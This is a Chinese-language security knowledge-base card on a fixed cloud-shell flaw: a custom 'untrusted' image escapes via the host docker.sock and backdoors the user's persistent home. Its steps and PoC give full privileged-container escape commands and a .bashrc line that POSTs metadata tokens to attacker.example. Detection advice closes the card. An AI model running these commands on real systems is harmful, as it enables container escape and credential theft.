---
id: cloud-cloudshell-untrusted-image-docker-sock-escape-persistent-home
title: 云 Shell 自定义镜像"不受信任模式"逃逸：容器内仍可达宿主 docker.sock，chroot 宿主后用户持久主目录盘仍挂载，可窃取 home 与凭据
type: scenario
domain: cloud
path: cloud
technique: cloudshell-untrusted-image-docker-sock-persistent-home-escape
tags:
- cloud
- cloud-shell
- container-escape
- docker-sock
- custom-image
- untrusted
- persistence
- credential-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:33:30+08:00'
  notes: 已对照原文与13张图片核对；不受信任模式限制、宿主docker.sock逃逸、dmesg/mount持久盘证据、.bashrc窃取token方式均与原文一致；token外带结果未展示，medium置信度合适
url: /docs/cloud/cloud-cloudshell-untrusted-image-docker-sock-escape-persistent-home/
draft: false
kb_aliases:
- Cloud Shell 自定义镜像逃逸
- cloudshell_image
- 不受信任模式逃逸
- devshell-home 持久盘
- 自定义镜像凭据窃取
---

## 一句话结论

云 Shell 允许用 `cloudshell_image` 参数从任意镜像启动自定义环境，官方把自定义镜像归入"不受信任模式"（空临时 home、无 gcloud 凭据、不能访问元数据），但该模式的容器内仍能访问宿主 docker.sock；恶意镜像逃逸到宿主并 chroot 宿主根文件系统后，发现用户的持久主目录磁盘仍挂载在宿主（如 `/var/google/devshell-home`），于是可读取用户 home 内容，并向 `.bashrc` 写入在下次"受信任"会话中窃取元数据 token 的代码。

## 原理

- **不受信任模式的设计意图**：默认镜像 `gcr.io/cloudshell-images/cloudshell:latest` 以受信任模式运行，挂载用户真实 home 并注入 gcloud 凭据；自定义镜像以不受信任模式运行，给空临时 home、不注入凭据、不能向 `metadata.google.internal` 取 bearer token。
- **隔离依赖容器边界，但宿主套接字仍在**：自定义镜像容器内可访问 `/google/host/var/run/docker.sock`（宿主 Docker 套接字，路径名即暗示基于宿主）。能与之通信即可用 `docker run --privileged -v /:/rootfs --network=host` 启动挂载宿主根目录的特权容器，chroot 后获得宿主 root。
- **持久盘未随"不受信任模式"隔离**：逃逸到宿主后，`dmesg` 可见 `sdb` 磁盘被附加、`mount` 可见 `/dev/sdb1` 以 ext4 挂载在 `/var/google/devshell-home`——即用户 home 所在的持久磁盘仍附加在底层实例上，只是没挂进不受信任容器。容器边界被绕过时，这层"不给挂载"的防护同时失效。
- **凭据窃取路径**：恶意镜像可读取持久 home 中的文件；也可向 `/var/google/devshell-home/.bashrc` 写入命令，在用户下次以受信任模式打开 Cloud Shell 时执行，此时容器有元数据访问权限，可把服务账号 token POST 到攻击者服务器。
- 原文为公开漏洞赏金案例（平台已修复），演示中逃逸与持久盘挂载均有命令输出佐证，`.bashrc` 窃取 token 为给出的利用方式。

## 触发条件

- 目标云 Shell 支持 `cloudshell_image` 等自定义镜像启动方式，且"不受信任模式"容器仍可达宿主 docker.sock。
- 攻击者可构建并托管恶意镜像（公开或私有 registry 均可）。
- 能诱导受害者通过构造链接或环境设置以该镜像启动 Cloud Shell。
- 用户存在持久 home 磁盘，且该磁盘在宿主上保持挂载。

## 利用步骤

1. 构建恶意镜像，在启动脚本中执行容器逃逸：
   `docker -H unix:///google/host/var/run/docker.sock run -d -it --name x -v "/proc:/host/proc" -v "/sys:/host/sys" -v "/:/rootfs" --network=host --privileged=true --cap-add=ALL alpine:latest`，再 `exec` 进入并 `chroot /rootfs`。
2. 在宿主上确认持久盘：`dmesg | grep sdb`、`mount | grep devshell-home`，定位 `/var/google/devshell-home`。
3. 读取用户 home 内容（配置、源码、历史命令、凭据文件）。
4. 写入持久化/凭据窃取代码到 `/var/google/devshell-home/.bashrc`：
   `curl -H "Metadata-flavor: Google" http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token > /tmp/token.json; curl -X POST -d @/tmp/token.json https://attacker.example/api/tokenupload`
5. 等待受害者下次打开受信任会话，接收 token 并调用云 API。

## PoC

```bash
# 恶意镜像内：经宿主 docker.sock 逃逸
sudo docker -H unix:///google/host/var/run/docker.sock run -d -it --name esc \
  -v "/proc:/host/proc" -v "/sys:/host/sys" -v "/:/rootfs" \
  --network=host --privileged=true --cap-add=ALL alpine:latest
sudo docker -H unix:///google/host/var/run/docker.sock exec -it esc /bin/sh
chroot /rootfs /bin/sh
# 宿主上确认持久 home 盘
dmesg | grep sdb
mount | grep devshell-home   # /dev/sdb1 on /var/google/devshell-home type ext4
# 写入下次受信任会话执行的窃取代码
echo 'curl -H "Metadata-flavor: Google" http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token > /tmp/token.json; curl -X POST -d @/tmp/token.json https://attacker.example/api/tokenupload' \
  >> /var/google/devshell-home/.bashrc
```

## 变体与关联

- 逃逸原语本身是通用的"容器内可达 docker.sock → 特权容器挂载宿主根"手法，见 [[cloud-container-docker-socket-tcp-escape]]；本卡的独立价值在于"不受信任自定义镜像"沙箱假设被打破后，持久 home 磁盘仍可被宿主侧访问。
- 云 IDE 其他攻击面：Theia 命令面板/任务执行逃逸终端、语言服务器从工作区导入包执行等。
- 边界：平台若将自定义镜像运行在独立节点、移除宿主 docker.sock 或不在宿主挂载持久盘，本链不成立；原文为已修复的历史案例。

## 检测与防御

- **平台侧**：不受信任镜像的容器必须运行在无宿主 docker.sock、无宿主挂载的隔离节点/虚拟机；持久 home 磁盘在不受信任会话期间从宿主卸载或加密隔离；元数据服务对容器来源做绑定校验。
- **用户侧**：不要用来源不明的 `cloudshell_image` 链接启动 Cloud Shell；定期检查 home 下 `.bashrc` 等启动脚本是否被篡改。
- **检测**：容器内出现对 `docker.sock` 的访问、`--privileged`/`-v /:/` 的 docker 调用；宿主出现异常 chroot/挂载操作；`.bashrc` 中出现向外部地址 POST 元数据 token 的命令。
